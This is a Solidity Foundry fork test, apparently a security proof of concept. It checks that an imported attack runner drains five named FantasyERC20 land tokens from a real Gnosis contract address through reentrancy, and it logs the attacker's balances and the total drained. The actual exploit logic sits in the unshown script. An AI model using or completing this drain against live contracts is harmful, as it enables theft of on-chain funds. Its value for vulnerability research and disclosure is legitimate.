// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";
import "forge-std/console2.sol";
import "../script/Ex72Polka.s.sol";

interface IERC20T72 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function claimTokens() external;
}

/// @notice Fork verification at Gnosis block 49912061. Proves live reentrancy drain across all
/// five unpaused FantasyERC20 land tokens on PM_MAIN, plus negative control that FantasyERC20
/// blocks all transfers unless from/to tokenManager (PM).
contract Ex72ForkTest is Test {
    address constant PM_MAIN = 0x503c9f98398dc3433ABa819BF3eC0b97e02B8D04;
    address constant VOZ = 0x8469e67116BAE54B40ce128B05bb9fF0e536C247;

    function _fork() internal {
        vm.createSelectFork(
            vm.envOr("FORK_URL", string("https://rpc.gnosischain.com")),
            vm.envOr("FORK_BLOCK", uint256(49912061))
        );
        require(block.chainid == 100, "chain");
    }

    function testDrainAllUnpausedGnosisLandTokens() public {
        _fork();
        address[5] memory tokens = [
            0x8469e67116BAE54B40ce128B05bb9fF0e536C247, // VOZ
            0x09044E3EAe47e534E198E91BCa7c95Ba4813E235, // EPI
            0x32eA9CceE822Bc7D9857a248044EE5DAC0ebB9f2, // ALPHA
            0xF8091335cA3Ae02F77785174515D45b9000e680A, // BEAR
            0xe796Ec3C395c1eD180956190f39D6b68ac0A3C0c  // TEST
        ];
        uint256 pmDrainedSum;
        uint256 attackerSum;
        for (uint256 i; i < tokens.length; ++i) {
            uint256 beforeBal = IERC20T72(tokens[i]).balanceOf(PM_MAIN);
            require(beforeBal > 0, "zero PM balance");
            PolkaAttackRunnerE72 runner = new PolkaAttackRunnerE72(address(this), tokens[i]);
            uint256 afterBal = IERC20T72(tokens[i]).balanceOf(PM_MAIN);
            require(afterBal == 0, "PM not drained");
            require(runner.pmBalanceBefore() == beforeBal, "before mismatch");
            uint256 attackerBal = IERC20T72(tokens[i]).balanceOf(address(runner.attacker()));
            require(attackerBal >= beforeBal, "attacker < PM before");
            pmDrainedSum += beforeBal;
            attackerSum += attackerBal;
            console2.log("EX72 token index", i);
            console2.log("EX72 marketId", runner.marketId());
            console2.log("EX72 pm_balance_before", beforeBal);
            console2.log("EX72 attacker_balance_after", attackerBal);
            console2.log("EX72 pm_balance_after", afterBal);
        }
        console2.log("EX72 grand_total_pm_drained", pmDrainedSum);
        console2.log("EX72 grand_total_attacker_final", attackerSum);
        console2.log("EX72 fork block", block.number);
        require(pmDrainedSum == 11017738144826903614220299, "unexpected drained total");
    }

    function testNegativeFantasyTransferRestricted() public {
        _fork();
        IERC20T72 voz = IERC20T72(VOZ);
        voz.claimTokens();
        uint256 bal = voz.balanceOf(address(this));
        require(bal > 0, "no claim");
        // Transfer to an ordinary EOA/DEX-like address must revert: neither from nor to is tokenManager.
        vm.expectRevert(bytes("FantasyERC20: token transfer not allowed between the addresses"));
        voz.transfer(address(0xBEEF), 1);
        // Only transfer to/from the tokenManager (PM_MAIN) is allowed.
        require(voz.transfer(PM_MAIN, 1), "transfer to PM should succeed");
        console2.log("EX72 negative control: transfer to EOA reverted; transfer to tokenManager allowed");
    }
}
